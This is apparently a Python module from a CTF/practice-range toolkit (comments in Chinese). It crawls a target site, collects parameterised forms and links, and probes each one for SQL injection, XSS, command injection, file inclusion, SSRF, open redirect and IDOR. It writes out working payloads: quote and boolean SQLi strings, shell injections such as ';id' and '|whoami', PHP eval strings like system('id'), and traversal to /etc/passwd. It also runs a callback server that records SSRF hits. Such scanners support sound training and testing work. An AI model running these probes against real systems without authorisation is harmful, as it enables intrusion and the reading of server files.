"""hub —— 通用靶场/站点漏洞面探测：不认路径，认"原理"。

pikachu、DVWA、bWAPP、自研靶场的页面结构、参数名、表单 method 各不相同，
但漏洞的**判定证据**是同一套：

  SQL 注入   单引号引发 SQL 报错 / 1=1 与 1=2 响应长度或内容不同
  XSS        提交的标记原样出现在响应里（未编码）
  命令注入   提交 `; echo MARK` / `| echo MARK` / `$(echo MARK)` 后 MARK 出现在响应里
  文件包含   `../../../../etc/passwd` 或 `php://filter` 让响应里出现 `root:x:` / `<?php`
  文件下载   `..%2f` 让响应变成 attachment 或出现 `root:x:`
  文件上传   multipart 提交后回显落盘路径，且该路径可访问
  SSRF       让它请求我们自己的 HTTP 服务，响应里出现我们独有的 flag
  开放重定向 302 的 Location 指向我们给的地址
  CSRF       存在无 token 的状态变更表单
  越权       同一接口换 id 拿到别人的数据（响应差异）
  信息泄露   /.git/config、/.env、/phpinfo.php、备份文件

所以本模块只做三件事：
  1) crawl：从入口页顺着链接/表单把"有参数的入口"全收集起来（参数从页面里读，不预设名字）
  2) probe：对每个参数按上面的证据逐个探（行为判定，不看路径）
  3) deep：某个原理探到苗头，再交给对应的重模块（sqlx/xss/cmdi/lfi/upload）深挖
"""
from __future__ import annotations

import os
import re
import sys
import threading
import urllib.parse
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from .util import Budget, Run, hit, say, step, strip_tags, warn
from .web import Session

# 参数名只当"提示"，真正判定靠行为；但排序时先用它们把最可能的排前头
HINT = {
    "sqli": ("id", "uid", "userid", "name", "username", "uname", "user", "search",
             "keyword", "kw", "query", "q", "sort", "order", "email", "title", "pid"),
    "cmdi": ("ip", "host", "cmd", "command", "ping", "domain", "target", "exec",
             "code", "txt", "shell", "addr", "run"),
    "lfi": ("file", "filename", "page", "path", "include", "doc", "template",
            "tpl", "view", "load", "lang", "module", "dir", "folder"),
    "ssrf": ("url", "uri", "src", "image", "img", "site", "link", "fetch", "proxy", "path"),
    "redirect": ("url", "link", "redirect", "next", "return", "to", "goto",
                 "target", "r", "continue", "callback", "back"),
    "xss": ("name", "message", "content", "comment", "q", "search", "keyword",
            "title", "text", "msg", "input", "query"),
}
WRITE_FIELDS = ("message", "content", "comment", "text", "msg", "body", "note",
                "title", "name", "feedback", "guest", "memo", "post")


@dataclass
class Ep:
    """一个有参数的入口：GET 参数或 POST 表单。"""
    url: str
    method: str = "get"
    params: list[str] = field(default_factory=list)
    action: str = ""
    title: str = ""
    fixed: dict = field(default_factory=dict)     # 表单里的隐藏字段/按钮
    file: bool = False                            # 带 file 输入
    textarea: list = field(default_factory=list)  # 带 textarea（留言板类）

    def key(self) -> tuple:
        return (self.url, self.method, tuple(sorted(self.params)))


class FlagServer:
    """本地小 HTTP 服务：SSRF / 重定向 / 盲打类漏洞的"外部回连点"。

    GET /flag/<type>   → CTF2{hub_<type>_<随机>}，同时记下"被请求过"
    GET /hit/<type>    → 同样记一次命中，返回 OK
    """

    def __init__(self, host: str = "0.0.0.0", peer: str = ""):
        self.host = host
        self.peer = peer                      # 目标地址：用来算本机在目标眼里的 IP
        self.hits: dict[str, str] = {}
        # 预置全部类型，取 flag 时不会 KeyError；每类值互不相同
        self.flags: dict[str, str] = {
            k: "CTF2{hub_%s_%s}" % (k, __import__("secrets").token_hex(3))
            for k in ("sqli", "xss", "cmdi", "lfi", "ssrf", "redirect",
                      "upload", "download", "idor", "csrf", "write")}
        self.app = self

    def stop(self) -> None:
        try:
            self.srv.shutdown()
        except Exception:
            pass

    def _reachable_ip(self) -> str:
        """UDP connect 不发包，只让内核选出口网卡 —— 拿到的就是目标能回连到的本机 IP。"""
        import socket
        if not self.peer:
            return "127.0.0.1"
        try:
            c = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            c.connect((self.peer, 9))
            ip = c.getsockname()[0]
            c.close()
            return ip
        except OSError:
            return "127.0.0.1"

    def url(self, path: str = "/") -> str:
        return f"http://{self._reachable_ip()}:{self.port}{path}"

    def start(self) -> "FlagServer":
        outer = self

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):   # 回连日志静音，调试时设 CTF_DEBUG=1
                if os.environ.get("CTF_DEBUG"):
                    sys.stderr.write("[hub] %s\n" % (a[0] % a[1:] if len(a) > 1 else a[0]))

            def do_GET(self):
                p = urllib.parse.urlparse(self.path).path.strip("/")
                parts = p.split("/")
                kind = parts[1] if len(parts) > 1 else parts[0]
                outer.hits[kind] = outer.flags.get(kind, "hit")
                body = outer.flags.get(kind, "OK")
                raw = body.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

        self.srv = ThreadingHTTPServer((self.host, 0), H)
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        return self


def _links(html: str, base: str) -> list[str]:
    out = []
    for m in re.finditer(r"""href\s*=\s*["']([^"'#]+)["']""", html, re.I):
        out.append(urllib.parse.urljoin(base, m.group(1)))
    for m in re.finditer(r"""action\s*=\s*["']([^"']*)["']""", html, re.I):
        out.append(urllib.parse.urljoin(base, m.group(1) or base))
    return out


def _forms(html: str, page_url: str) -> list[Ep]:
    eps = []
    for fm in re.finditer(r"<form\b[^>]*>(.*?)</form>", html, re.I | re.S):
        tag, body = fm.group(0)[:400], fm.group(1)
        action = re.search(r"""action\s*=\s*["']([^"']*)["']""", tag, re.I)
        method = (re.search(r"""method\s*=\s*["']?(\w+)""", tag, re.I) or [None, "get"])[1]
        url = urllib.parse.urljoin(page_url, action.group(1)) if action else page_url
        names = []
        fixed = {}
        has_file = False
        for inp in re.finditer(r"<input\b[^>]*>", body, re.I):
            t = inp.group(0)
            n = re.search(r"""name\s*=\s*["']([^"']+)["']""", t, re.I)
            ty = (re.search(r"""type\s*=\s*["']?(\w+)""", t, re.I) or [None, "text"])[1].lower()
            if not n:
                continue
            nm = n.group(1)
            if ty in ("submit", "button", "reset"):
                fixed[nm] = "submit"
            elif ty == "file":
                has_file = True
                names.append(nm)
            elif ty in ("hidden",):
                fixed[nm] = ""
            else:
                names.append(nm)
        areas = [m.group(1) for m in re.finditer(r"""<textarea[^>]*name\s*=\s*["']([^"']+)["']""",
                                                 body, re.I)]
        eps.append(Ep(url=url, method=method.lower(), params=names + areas,
                      action=url, fixed=fixed, file=has_file, textarea=areas))
    return eps


def _param_links(html: str, page_url: str) -> list[Ep]:
    """页面里的 <a href="x.php?file=...">：把参数名抠出来当入口。"""
    eps = []
    for m in re.finditer(r"""href\s*=\s*["']([^"']+\?[^"']+)["']""", html, re.I):
        u = urllib.parse.urljoin(page_url, m.group(1))
        q = urllib.parse.urlparse(u).query
        names = [k for k, _ in urllib.parse.parse_qsl(q, keep_blank_values=True)]
        if names:
            base = u.split("?")[0]
            eps.append(Ep(url=base, method="get", params=names, action=base))
    return eps


def crawl(root: str, max_pages: int = 150, budget: float = 120) -> list[Ep]:
    """广度爬：同源链接 + 表单 + 带参链接，去重后返回入口列表。"""
    s = Session(timeout=8)
    host = urllib.parse.urlparse(root).netloc
    seen: set[str] = set()
    queue = [root]
    eps: dict[tuple, Ep] = {}
    t0 = __import__("time").time()

    while queue and len(seen) < max_pages:
        if __import__("time").time() - t0 > budget:
            warn(f"爬取超时（{len(seen)} 页），用已收集的入口继续")
            break
        u = queue.pop(0)
        if u in seen:
            continue
        seen.add(u)
        if urllib.parse.urlparse(u).netloc != host:
            continue
        try:
            r = s.get(u)
        except Exception:
            continue
        if r.status >= 400:
            continue
        html = r.text
        for ep in _forms(html, u) + _param_links(html, u):
            eps.setdefault(ep.key(), ep)
        for l in _links(html, u):
            l = l.split("#")[0]
            if urllib.parse.urlparse(l).netloc != host:
                continue
            if re.search(r"\.(css|js|png|jpe?g|gif|svg|ico|woff2?|ttf|map)$", l, re.I):
                continue
            if re.search(r"(logout|signout|exit|del|delete|remove)", l, re.I):
                continue
            if l not in seen and len(queue) < max_pages * 3:
                queue.append(l)
    say(f"  爬到 {len(seen)} 页，收集入口 {len(eps)} 个")
    return list(eps.values())


def _order(eps: list[Ep], kind: str) -> list[Ep]:
    hint = HINT[kind]
    return sorted(eps, key=lambda e: any(p.lower() in hint for p in e.params), reverse=True)


def _plain(html: str) -> str:
    return re.sub(r"\s+", " ", strip_tags(html)).strip()


# ---------------------------------------------------------------- 行为探针

def probe(ep: Ep, flags: FlagServer, budget: float = 120, out: Run | None = None) -> list[dict]:
    """对一个入口跑全部原理探针，返回命中的证据列表。"""
    s = Session(timeout=8)
    found: list[dict] = []
    bud = Budget(budget)
    flags.hits.pop("ssrf", None)      # 回连证据按入口重算，避免跨入口串味
    flags.hits.pop("redirect", None)
    p0 = ep.params[0] if ep.params else ""
    if not p0:
        return found

    def send(value: str, param: str = "", extra: dict | None = None):
        param = param or p0
        data = {**ep.fixed, **(extra or {}), param: value}
        if ep.method == "post":
            return s.post(ep.url, data=data)
        return s.get(ep.url, params=data)

    base = send("1")
    bt = _plain(base.text)
    blen = len(base.text)

    # 1) SQL 注入：报错 + 布尔差异
    err = send("1'")
    et = _plain(err.text)
    if re.search(r"(You have an error in your SQL syntax|MySQL server version|"
                 r"mysql_fetch_|mysqli?_|Warning.*mysql|ORA-\d{5}|SQLite3?::|"
                 r"SQLSTATE\[|unclosed quotation mark|pg_query|Incorrect syntax near)", et, re.I):
        found.append({"kind": "sqli", "param": p0, "why": "单引号触发 SQL 报错",
                      "status": "PASS"})
    else:
        a = send("1' and 1=1-- -")
        b = send("1' and 1=2-- -")
        if a.text != b.text and abs(len(a.text) - len(b.text)) > 0 and "and 1=1" not in a.text:
            found.append({"kind": "sqli", "param": p0,
                          "why": f"布尔差异 {len(a.text)}B vs {len(b.text)}B", "status": "PASS"})

    # 2) XSS：标记原样回显
    mark = f"hubx{__import__('random').randint(1000, 9999)}"
    r = send(f'<b>{mark}</b>')
    if f"<b>{mark}</b>" in r.text:
        found.append({"kind": "xss", "param": p0, "why": "标签原样回显（未编码）", "status": "PASS"})
    elif mark in r.text:
        found.append({"kind": "xss", "param": p0, "why": "值回显但被编码，存疑", "status": "PART"})

    # 3) 命令注入：三种分隔符 + echo 标记
    # 命令注入：用"payload 里没有的输出"作为证据（ver / id / whoami 的真实输出）
    #   Windows 的 cmd 没有 $((…))，所以算数那招只在 bash 下有效，跨平台改用固定命令的标志输出
    EXEC_PROOF = (r"Microsoft Windows", r"uid=\d+\(\w+\)",
                  r"nt authority\\", r"\bwww-data\b", r"\bsystem32\b",
                  r"\bWindows IP", r"\bPing statistics\b|\b数据包\b")
    shell_payloads = ("127.0.0.1&ver", "127.0.0.1|ver", ";ver", "|ver", "&ver",
                      "127.0.0.1;id", ";id", "127.0.0.1|id", "|id",
                      ";whoami", "|whoami", "127.0.0.1&whoami")
    for inj in shell_payloads:
        rr = send(inj)
        if any(re.search(pt, rr.text, re.I) for pt in EXEC_PROOF):
            found.append({"kind": "cmdi", "param": p0,
                          "why": f"`{inj}` → 命令真实输出（ver/id/whoami）", "status": "PASS"})
            break
    else:
        # PHP 代码执行（eval 型入口）：system('id') 或 print(算数结果)
        x_, y_ = __import__("random").randint(211, 877), __import__("random").randint(211, 877)
        for inj in ("system('id');", "print(9313*7);", f"print({x_}*{y_});", "phpinfo();"):
            rr = send(inj)
            if re.search(r"uid=\d+\(\w+\)", rr.text) or "PHP Version" in rr.text:
                found.append({"kind": "cmdi", "param": p0, "why": f"`{inj}` PHP 执行回显",
                              "status": "PASS"})
                break
            if inj.startswith("print(") and str(x_ * y_) in rr.text and str(x_ * y_) not in inj:
                found.append({"kind": "cmdi", "param": p0,
                              "why": f"`{inj}` 输出 {x_ * y_}", "status": "PASS"})
                break

    # 4) 文件包含 / 目录穿越读文件
    for inj in ("../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc/passwd",
                "/etc/passwd", "php://filter/convert.base64-encode/resource=index.php"):
        rr = send(inj, param="".join(p for p in ep.params if p.lower() in HINT["lfi"]) or p0)
        if re.search(r"root:x:0:0|daemon:x:1:1", rr.text):
            found.append({"kind": "lfi", "param": p0, "why": f"`{inj}` 读出 /etc/passwd",
                          "status": "PASS"})
            break
        if re.search(r"^[A-Za-z0-9+/]{80,}={0,2}$", _plain(rr.text).strip()):
            found.append({"kind": "lfi", "param": p0, "why": "php://filter 返回 base64 源码",
                          "status": "PASS"})
            break
    else:
        # 越界被 open_basedir 挡住时，仍可用"同目录换文件响应不同"证明 include 生效
        cands = [x for x in ep.params if x.lower() in HINT["lfi"]]
        pv = cands[0] if cands else ""
        lens = {}
        # 只在"参数名像文件参数"时做；且先发两次同样的请求，长度会变的页（留言板/列表）直接跳过
        if pv:
            a1 = len(send("index.php", param=pv).text)
            a2 = len(send("index.php", param=pv).text)
            if a1 != a2:
                pv = ""
        if pv:
            for name in ("index.php", "about.php", "file1.php", "home.php"):
                lens[name] = len(send(name, param=pv).text)
        if lens and len(set(lens.values())) > 1 and max(lens.values()) - min(lens.values()) > 50:
            found.append({"kind": "lfi", "param": pv,
                          "why": f"包含生效但越界受限 {lens}", "status": "PART"})

    # 5) SSRF：让它访问我们的 flag 服务
    fk = "ssrf"
    u = flags.url(f"/flag/{fk}")
    for p in [x for x in ep.params if x.lower() in HINT["ssrf"]] or ep.params[:2]:
        flags.hits.pop(fk, None)
        rr = send(u, param=p)
        if fk in flags.hits or (flags.flags.get(fk) and flags.flags[fk] in rr.text):
            found.append({"kind": "ssrf", "param": p, "why": "服务端取回我们的 flag",
                          "status": "PASS", "flag": flags.flags[fk]})
            break

    # 6) 开放重定向：不跟随跳转，直接看 Location / JS 跳转 / meta refresh
    rk = "redirect"
    rurl = flags.url(f"/hit/{rk}")
    s_nf = Session(timeout=8, follow=False)
    for p in [x for x in ep.params if x.lower() in HINT["redirect"]] or ep.params[:2]:
        data = {**ep.fixed, p: rurl}
        try:
            rr = (s_nf.post(ep.url, data=data) if ep.method == "post"
                  else s_nf.get(ep.url, params=data))
        except Exception:
            continue
        loc = ""
        try:
            loc = rr.headers.get("Location", "") or rr.headers.get("location", "")
        except Exception:
            loc = ""
        body = rr.text or ""
        if rk in flags.hits:
            found.append({"kind": "redirect", "param": p,
                          "why": f"目标真的请求了我们的地址（{rr.status}）", "status": "PASS"})
            break
        if rurl in loc or (rr.status in (301, 302, 303, 307) and rurl in body):
            found.append({"kind": "redirect", "param": p, "why": f"{rr.status} → {loc}", "status": "PASS"})
            break
        if re.search(r"(location\.href|window\.location|meta\s+http-equiv=['\"]?refresh)",
                     body, re.I) and rurl in body:
            found.append({"kind": "redirect", "param": p, "why": "页面 JS/meta 跳转到我们的地址",
                          "status": "PASS"})
            break

    # 7) 越权：同一入口换 id 看响应是否变化（只判定，不取数据）
    if re.search(r"id|uid|no|num", " ".join(ep.params), re.I):
        a = send("1")
        b = send("2")
        if abs(len(a.text) - len(b.text)) > 20:
            found.append({"kind": "idor", "param": p0,
                          "why": f"id=1/{len(a.text)}B vs id=2/{len(b.text)}B", "status": "PART"})

    if out:
        for f in found:
            out.save(f"probe_{ep.url.split('/')[-1] or 'root'}.txt",
                     f"{f['kind']}\t{f['param']}\t{f['why']}\t{f.get('flag','')}")
    return found


def report(rows: list[dict]) -> None:
    if not rows:
        warn("没有命中任何原理级证据")
        return
    print()
    print("  " + "-" * 78)
    print(f"  {'入口':<44}{'原理':<10}{'结论':<8}证据")
    print("  " + "-" * 78)
    for r in rows:
        path = urllib.parse.urlparse(r["url"]).path or "/"
        print(f"  {path[:43]:<44}{r['kind']:<10}{r['status']:<8}{r['why']}")
    print("  " + "-" * 78)


def run_hub(root: str, budget: float = 240, max_pages: int = 150, kinds: tuple | None = None) -> int:
    """爬 → 探 → 汇总。返回命中条目数（0 表示没探到原理级证据）。"""
    step(f"通用漏洞面探测 {root}")
    peer = urllib.parse.urlparse(root).hostname or ""
    fs = FlagServer(peer=peer).start()
    for k in ("ssrf", "redirect", "xss"):
        fs.flags[k] = f"CTF2{{hub_{k}_{__import__('random').randint(100000, 999999)}}}"
    say(f"  回连服务: {fs.url('/')}（监听 0.0.0.0:{fs.port}，目标需能连到这个 IP）")

    eps = crawl(root, max_pages=max_pages, budget=max(60, budget * 0.5))
    if not eps:
        warn("没爬到任何带参数的入口 —— 检查入口是不是单页应用/需要登录")
        return 0

    # 先打"参数名最像漏洞点"的入口：url/redirect/file/cmd/ip/id 这些高信号排在前面
    strong = set().union(*HINT.values())
    eps.sort(key=lambda e: sum(1 for p in e.params if p.lower() in strong), reverse=True)

    rows: list[dict] = []
    seen: set[tuple] = set()
    t0 = __import__("time").time()
    for i, ep in enumerate(eps):
        left = budget - (__import__("time").time() - t0)
        if left <= 5:
            warn(f"预算用完，跳过剩余 {len(eps) - i} 个入口")
            break
        if ep.file:                                  # 上传入口单独判
            rows.append({"url": ep.url, "kind": "upload", "param": ep.params[0] if ep.params else "",
                         "why": "存在 file 输入，交 upload 模块", "status": "PART"})
            continue
        if ep.textarea:                              # 留言板类：先记下来，plant 阶段写 flag
            rows.append({"url": ep.url, "kind": "write", "param": ep.textarea[0],
                         "why": "存在 textarea，可写库/页面（储型 XSS/留言板）", "status": "PART"})
        try:
            for f in probe(ep, fs, budget=min(30, left)):
                if kinds and f["kind"] not in kinds:
                    continue
                k = (f["kind"], f["param"], ep.url)
                if k in seen:
                    continue
                seen.add(k)
                f["url"] = ep.url
                rows.append(f)
                fl = f.get("flag") or fs.flags.get(f["kind"], "")
                hit(f"{f['kind']} @ {urllib.parse.urlparse(ep.url).path} ({f['param']}) "
                    + (fl if fl else f["why"]))
        except Exception as e:                       # 单个入口炸了不影响整体
            warn(f"{ep.url} 探测异常: {e}")

    report(rows)
    kinds_seen = sorted({r["kind"] for r in rows})
    say(f"  命中原理: {' '.join(kinds_seen) or '无'}")
    return len(rows)
